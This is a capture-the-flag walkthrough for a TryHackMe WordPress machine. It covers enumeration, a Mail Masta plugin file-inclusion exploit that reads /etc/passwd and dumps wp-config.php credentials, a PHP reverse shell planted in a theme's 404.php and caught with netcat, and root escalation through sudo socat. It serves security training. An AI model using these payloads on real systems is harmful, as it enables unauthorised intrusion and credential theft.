All-In-One TryHackMe Walkthrough

Begin by nmapping the machine. 

```bash

sudo nmap -T4 -sS -O -Pn -sV 10.201.64.69
[sudo] password for malware:
Starting Nmap 7.98 ( https://nmap.org ) at 2025-11-04 11:30 -0700
Nnap scan report for 18.201.64.69
Host is up (8.12s latency).
Not shown: 997 closed tcp ports (reset)
PORT  STATE SERVICE VERSION
21/tcp open ftp  vsftpd 3.0.5
22/tcp open ssh  OpenSSH 8.2p1 Ubuntu 4ubuntud.13 (Ubuntu Linux; protocol 2.8)
80/tcp open http  Apache httpd 2.4.41 ((Ubuntu))
Device type: general purpose
Running: Linux 4.X
0S CPE: cpe:/o:linux:linux_kernel:4.15
0S details: Linux 4.15
Network Distance: 5 hops
Service Info: 0Ss: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

0S and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.22 seconds

```

Notice that port 80 is open, we navigate to the web address http://10.201.64.69

<insert image>

Landing on a default apache page doesn't really give us anything, let's enumerate it using gobuster.

```bash

gobuster dir -u http://10.201.64.69 -w /usr/share/wordlists/dirb/medium.txt -t 20 -q

```
We see the output:

```bash

.hta              (Status: 403)
.htpasswd	        (Status: 403)
.htaccess	        (Status: 403)
.index.html	      (Status: 200)
server-status	    (Status: 403)
hackathons        (Status: 200) 
wordpress	        (Status: 301) [--> http://<server>/wordpress/]


```
Let's use wpscan to see if we can uncover any exploits or vulnerabilities 

```bash

wpscan --url http://10.201.64.69/wordpress

```
We did find some vulnerabilities, in the meantime let's look around at the directories that we enumerated. 


Make note of wordpress, we'll be exploiting this later. In the meantime lets navigate to the website that was listed. 

```bash

http://<server>/wordpress

```
Navigating here brings us to this screen:

<img width="1274" height="1438" alt="4  navigating to wordpress" src="https://github.com/user-attachments/assets/ca9ff756-1661-451d-8956-a64cbbf777b9" />

After some digging around we find this webpage with only this as it's text

<img width="838" height="56" alt="7  hackathon page" src="https://github.com/user-attachments/assets/dbf4bd85-91a0-4935-9399-bb43ada324db" />

Further inspecting the page source gives another clue. 

<img width="633" height="128" alt="8  hackathon html" src="https://github.com/user-attachments/assets/ac24ef75-120b-4ca8-a7d7-dd8fb0e4160c" />

Based on the clues that we've been given we can assume that this is going to be a vigenre cipher. If you need the key, pay close attention to the line before the cipher.

Decrpyting this gives us the output

```bash

Try H@ckme@123

```

Looks like we have the password for an account, but which account? Let's refer back to exploitDB and search for "WordPress Plugin Mail Masta"

ExploitDB: https://www.exploit-db.com/exploits/40290

There's a specifc line that were looking for that will allow us to grab the list of users:

```bash

http://<server>//wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd

```

Lets encode this with basic base64 so that we can extract the information by using:

```bash

http://<server>/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=php://filter/convert.base64-encode/resource=/var/www/html/wordpress/wp-config.php

```

Decode it using your preferred method, I ran:

```bash

echo -n <encoded information> | base64 -d 

```
<insert 13. after base64 decoded png>

From this we are given the following information:

```bash

define('DB_NAME', 'wordpress');
define('DB_USER', 'elyana');
define('DB_PASSWORD', 'H@ckme@123');
define('DB_HOST', 'localhost');

```

Log into the user's wordpress account and navigate to the dashboard > appearance > theme editor 

This is where we are going to inject our payload to get the PHP reverse shell (curtousy of pentestmonkey).

Inject this code into 404.php

<img width="841" height="418" alt="16  updating php reverse shell - github" src="https://github.com/user-attachments/assets/2c959318-6eb1-4a3d-8cea-c858f1190156" />

Start your netcat listener:

```bash 

nc -lvnp 4343

```
Then trigger the payload:

```bash

curl http://10.201.114.154/wordpress/wp-content/themes/twentytwenty/404.php

```

I prefer to upgrade my shell by suspending the process and then invoking it again with:

```bash

stty raw -echo ; fg

```

We can speed up the process of finding the user flag by running the command:

```bash

find / -user elyana -type f 2>&1 | grep -v "Permission"

```

Some interesting credentials are found in:

```bash 

/etc/mysql/conf.d/private.txt

```

Change user accounts to elyana to grab the first flag. 

After the first flag is found we can now get the root flag. 

Execute the command:

```bash

sudo -l 

```

We can see that the user elyana has sudo permissions to:

```bash

/usr/bin/socat

```

We can exploit socat with the following command to get the root flag:

```bash

sudo socat stdin exec:/bin/sh

```

Congratulations, you found the root flag and completed the room!
